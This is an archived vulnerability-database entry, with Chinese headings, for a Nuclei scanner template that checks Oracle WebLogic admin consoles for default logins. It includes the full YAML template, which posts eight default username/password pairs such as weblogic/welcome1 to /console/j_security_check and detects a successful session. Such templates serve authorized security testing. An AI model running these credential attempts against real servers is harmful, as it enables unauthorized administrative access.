---
title: 'weblogic-weak-login: WebLogic Default Login'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: weblogic
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/weblogic/weblogic-weak-login.yaml
biupoc_url: https://poc.biu.life/ti/rZaKNEnJI92MCZIokSsLYYQgXAOYS-lZaK0VDoixtVtAFIZvAfaRloJeBDoGK6lGEuDCB-Tc9r_46Vsw
references:
- https://github.com/vulhub/vulhub/blob/master/weblogic/weak_password/README.md
- https://www.acunetix.com/vulnerabilities/web/weblogic-admin-console-weak-credentials/
- https://www.invicti.com/web-application-vulnerabilities/weblogic-admin-console-weak-credentials
- https://dl.packetstormsecurity.net/papers/attack/hacking-weblogic.pdf
- https://forums.oracle.com/ords/apexds/post/integrated-weblogic-server-default-credentials-9492
- https://www.tenable.com/audits/items/TNS_Oracle_WebLogic_11_Security_Guide_Linux.audit:61835c2db27cff255ff7f647cf803d14
- https://github.com/projectdiscovery/nuclei-templates/issues/8699
- http://cirt.net/passwords?criteria=weblogic
---

# weblogic-weak-login: WebLogic Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rZaKNEnJI92MCZIokSsLYYQgXAOYS-lZaK0VDoixtVtAFIZvAfaRloJeBDoGK6lGEuDCB-Tc9r_46Vsw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weblogic
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WebLogic default login credentials were discovered.

## PoC

```yaml
id: weblogic-weak-login

info:
  name: WebLogic Default Login
  author: pdteam
  severity: high
  description: WebLogic default login credentials were discovered.
  reference:
    - https://github.com/vulhub/vulhub/tree/master/weblogic/weak_password
    - https://www.s-squaresystems.com/weblogic-default-admin-users-password-change/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 16
  tags: default-login,weblogic,vulhub,vuln

http:
  - raw:
      - |
        GET /console/ HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /console/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{ username }}&j_password={{ password }}&j_character_encoding=UTF-8

    attack: pitchfork
    payloads:
      username:
        - weblogic
        - weblogic
        - weblogic
        - weblogic
        - weblogic
        - admin
        - admin
        - system
      password:
        - weblogic
        - weblogic1
        - welcome1
        - Oracle@123
        - weblogic123
        - 12345678
        - security
        - password
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "/console/index.jsp"
          - "ADMINCONSOLESESSION"
        condition: and

      - type: status
        status:
          - 302
# digest: 4a0a004730450220266ca92d38b180d9922223fd5a7be963edc6d9d0e969bf31dda08ee66cdd86f5022100882f2d8db0980a82142c770aa34b6fb34e26edf849a4323ac2eb08b341627f14:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weblogic-weak-login-weblogic-default-login.yaml`](../../pocs/2025/2025_weblogic-weak-login-weblogic-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/weblogic/weblogic-weak-login.yaml
- https://github.com/vulhub/vulhub/blob/master/weblogic/weak_password/README.md
- https://www.acunetix.com/vulnerabilities/web/weblogic-admin-console-weak-credentials/
- https://www.invicti.com/web-application-vulnerabilities/weblogic-admin-console-weak-credentials
- https://dl.packetstormsecurity.net/papers/attack/hacking-weblogic.pdf
- https://forums.oracle.com/ords/apexds/post/integrated-weblogic-server-default-credentials-9492
- https://www.tenable.com/audits/items/TNS_Oracle_WebLogic_11_Security_Guide_Linux.audit:61835c2db27cff255ff7f647cf803d14
- https://github.com/projectdiscovery/nuclei-templates/issues/8699
- http://cirt.net/passwords?criteria=weblogic
